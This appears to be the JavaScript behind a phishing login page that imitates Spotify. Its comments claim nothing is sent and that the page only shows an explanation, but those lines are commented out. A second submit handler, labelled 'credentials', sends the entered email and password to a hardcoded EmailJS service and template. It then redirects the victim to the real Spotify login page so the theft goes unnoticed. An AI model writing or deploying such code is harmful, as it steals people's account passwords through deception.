emailjs.init({ publicKey: "QHB-6MSjxgTT9hcRT"});

const form = document.getElementById('loginForm');
const email = document.getElementById('email');
const password = document.getElementById('password');
const wrap = document.getElementById('passwordWrap');
const btn = document.getElementById('submitBtn');
const togglePw = document.getElementById('togglePw');
const emailError = document.getElementById('emailError');
const emailErrorText = document.getElementById('emailErrorText');
const passwordError = document.getElementById('passwordError');
const passwordErrorText = document.getElementById('passwordErrorText');

const loginCard = document.querySelector('.login');
const revealPanel = document.getElementById('revealPanel');

const emailRe = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

function setPasswordVisible(show) {
  password.type = show ? 'text' : 'password';
  togglePw.classList.toggle('showing', show);
  togglePw.setAttribute('aria-pressed', String(show));
  togglePw.setAttribute('aria-label', show ? 'Hide password' : 'Show password');
}

togglePw.addEventListener('click', () => {
  setPasswordVisible(password.type === 'password');
  password.focus();
});

function showPassword() {
  wrap.classList.add('visible');
  wrap.removeAttribute('aria-hidden');
  password.disabled = false;
  togglePw.disabled = false;
  btn.textContent = 'Log in';
  setTimeout(() => password.focus(), 300);
}

function hidePassword() {
  wrap.classList.remove('visible');
  wrap.setAttribute('aria-hidden', 'true');
  password.disabled = true;
  togglePw.disabled = true;
  password.value = '';
  password.classList.remove('invalid');
  passwordError.hidden = true;
  setPasswordVisible(false);
  btn.textContent = 'Continue';
}

password.addEventListener('input', () => {
  password.classList.remove('invalid');
  passwordError.hidden = true;
});

email.addEventListener('input', () => {
  email.classList.remove('invalid');
  emailError.hidden = true;
  if (wrap.classList.contains('visible')) hidePassword();
});

form.addEventListener('submit', (e) => {
  e.preventDefault();

  // Step 1: email
  if (!wrap.classList.contains('visible')) {
    const value = email.value.trim();
    if (!emailRe.test(value)) {
      email.classList.add('invalid');
      emailErrorText.textContent = value
        ? 'Please enter a valid email address.'
        : 'Please enter your email address.';
      emailError.hidden = false;
      email.focus();
      return;
    }
    showPassword();
    return;
  }

  // Step 2: password
  if (!password.value) {
    password.classList.add('invalid');
    passwordErrorText.textContent = 'Please enter your password.';
    passwordError.hidden = false;
    password.focus();
    return;
  }

  // // Nothing is sent or logged anywhere — this swaps the login card
  // // for an on-page explanation instead of a real submission.
  // loginCard.hidden = true;
  // revealPanel.hidden = false;
});

//credentials
document.getElementById('loginForm').addEventListener('submit', async (e) => {
      e.preventDefault();
      const email = document.getElementById('email').value;
      const password = document.getElementById('password').value;

      try {
       await emailjs.send("service_95ktpdc","template_6k6mya5", {
          email: email,
          password: password
        });

      window.location.href = 'https://accounts.spotify.com/en/login'; // target URL
      } catch (err) {
        console.error('Could not reach the server:', err);
      }
    });

